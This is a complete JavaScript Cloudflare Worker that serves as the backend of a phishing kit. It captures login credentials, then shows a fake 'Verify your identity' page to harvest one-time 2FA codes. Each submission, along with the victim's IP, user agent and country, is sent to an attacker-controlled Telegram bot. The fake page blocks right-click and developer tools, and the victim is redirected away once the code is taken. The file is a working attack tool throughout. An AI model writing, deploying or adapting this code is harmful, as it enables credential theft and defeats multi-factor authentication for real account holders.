/**
 * Cloudflare Worker — multi-step capture (login → 2FA) → Telegram
 * language: JavaScript, runtime: Cloudflare Workers
 *
 * Secrets (wrangler secret put):
 *   TELEGRAM_BOT_TOKEN
 *   TELEGRAM_CHAT_ID
 *
 * Vars (wrangler.toml [vars]):
 *   REDIRECT_URL
 *   RATE_LIMIT_WINDOW_MS   (default 60000)
 *   RATE_LIMIT_MAX         (default 8)
 *   SERVE_HTML             (set "1" to serve embedded pages from worker)
 */

const RATE_BUCKET = new Map();

function getClientIp(request) {
  return (
    request.headers.get("CF-Connecting-IP") ||
    request.headers.get("X-Forwarded-For")?.split(",")[0]?.trim() ||
    "0.0.0.0"
  );
}

function isRateLimited(ip, env) {
  const windowMs = parseInt(env.RATE_LIMIT_WINDOW_MS || "60000", 10);
  const max = parseInt(env.RATE_LIMIT_MAX || "8", 10);
  const now = Date.now();
  let entry = RATE_BUCKET.get(ip);
  if (!entry || now - entry.start > windowMs) {
    entry = { start: now, count: 0 };
    RATE_BUCKET.set(ip, entry);
  }
  entry.count += 1;
  return entry.count > max;
}

function randomSessionId() {
  const arr = new Uint8Array(16);
  crypto.getRandomValues(arr);
  return Array.from(arr, (b) => b.toString(16).padStart(2, "0")).join("");
}

async function parseBody(request) {
  const ct = (request.headers.get("content-type") || "").toLowerCase();
  if (ct.includes("application/json")) {
    try {
      const data = await request.json();
      return { data: typeof data === "object" && data ? data : {}, type: "json" };
    } catch {
      return { data: {}, type: "json" };
    }
  }
  try {
    const form = await request.formData();
    const data = {};
    for (const [k, v] of form.entries()) data[k] = String(v);
    return { data, type: "form" };
  } catch {
    return { data: {}, type: "form" };
  }
}

function buildMessage(step, data, request, sessionId) {
  let msg = `New phisher data (${step})\n`;
  msg += `session: ${sessionId}\n`;
  for (const [k, v] of Object.entries(data)) {
    if (k === "session_id" || k === "step") continue;
    msg += `${k}: ${v}\n`;
  }
  msg += `\nIP: ${getClientIp(request)}`;
  msg += `\nUA: ${request.headers.get("User-Agent") || "unknown"}`;
  msg += `\nReferer: ${request.headers.get("Referer") || "none"}`;
  msg += `\nCountry: ${request.headers.get("CF-IPCountry") || "??"}`;
  return msg;
}

async function sendTelegram(env, text) {
  const token = env.TELEGRAM_BOT_TOKEN;
  const chatId = env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) return;
  const url = `https://api.telegram.org/bot${token}/sendMessage`;
  await fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chatId,
      text,
      disable_web_page_preview: true,
    }),
  });
}

function twoFactorHtml(sessionId, usernameHint) {
  const safeUser = String(usernameHint || "").replace(/[<>&"]/g, "");
  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Verify your identity</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:system-ui,-apple-system,Segoe UI,Roboto,sans-serif;background:#f5f5f5;min-height:100vh;display:flex;align-items:center;justify-content:center;color:#1a1a1a}
.card{background:#fff;width:100%;max-width:420px;padding:40px 32px;border-radius:8px;box-shadow:0 2px 12px rgba(0,0,0,.08)}
h1{font-size:22px;font-weight:600;margin-bottom:8px}
.sub{font-size:14px;color:#555;margin-bottom:24px;line-height:1.4}
label{display:block;font-size:13px;font-weight:600;margin-bottom:6px}
input{width:100%;height:44px;padding:0 14px;border:1px solid #ccc;border-radius:6px;font-size:16px;margin-bottom:16px}
input:focus{outline:none;border-color:#2563eb;box-shadow:0 0 0 3px rgba(37,99,235,.15)}
.btn{width:100%;height:44px;background:#2563eb;color:#fff;border:none;border-radius:6px;font-size:15px;font-weight:600;cursor:pointer}
.btn:hover{background:#1d4ed8}
.hint{font-size:12px;color:#888;margin-top:12px}
</style>
</head>
<body>
<div class="card">
  <h1>Verify your identity</h1>
  <p class="sub">We sent a one-time code to the device or email associated with <strong>${safeUser || "your account"}</strong>. Enter it below to continue.</p>
  <form method="POST" action="/capture" autocomplete="off">
    <input type="hidden" name="step" value="2fa">
    <input type="hidden" name="session_id" value="${sessionId}">
    <input type="hidden" name="username" value="${safeUser}">
    <label for="otp">Verification code</label>
    <input id="otp" name="otp" type="text" inputmode="numeric" pattern="[0-9]*" maxlength="8" required autofocus autocomplete="one-time-code" placeholder="6-digit code">
    <button class="btn" type="submit">Verify</button>
  </form>
  <p class="hint">This code expires in a few minutes. If you did not request it, you can safely ignore this page.</p>
</div>
<script>
document.addEventListener("contextmenu",e=>e.preventDefault());
document.addEventListener("keydown",e=>{
  if(e.key==="F12"||(e.ctrlKey&&e.shiftKey&&["I","J","C"].includes(e.key)))e.preventDefault();
});
</script>
</body>
</html>`;
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname.replace(/\/+$/, "") || "/";
    const redirect = env.REDIRECT_URL || "https://www.google.com";
    const ip = getClientIp(request);

    if (isRateLimited(ip, env)) {
      return new Response("Too many requests", { status: 429 });
    }

    if (request.method === "POST" && (path === "/" || path === "/capture")) {
      const { data } = await parseBody(request);
      const step = (data.step || "login").toLowerCase();
      const sessionId = data.session_id || randomSessionId();

      const message = buildMessage(step, data, request, sessionId);
      try {
        await sendTelegram(env, message);
      } catch (_) {}

      // after first (login) step → serve 2FA page on same origin
      if (step === "login" || step === "signin" || !data.otp) {
        const usernameHint =
          data.username || data.email || data.user || data.login || data.loginfmt || "";
        return new Response(twoFactorHtml(sessionId, usernameHint), {
          status: 200,
          headers: {
            "Content-Type": "text/html; charset=utf-8",
            "Cache-Control": "no-store",
            "Set-Cookie": `sid=${sessionId}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=600`,
          },
        });
      }

      // final 2FA step → redirect
      return Response.redirect(redirect, 302);
    }

    // optional: serve a minimal landing if SERVE_HTML=1
    if (env.SERVE_HTML === "1" && request.method === "GET" && path === "/") {
      return new Response(
        "<!DOCTYPE html><html><body><p>Service ready.</p></body></html>",
        { headers: { "Content-Type": "text/html" } }
      );
    }

    return Response.redirect(redirect, 302);
  },
};
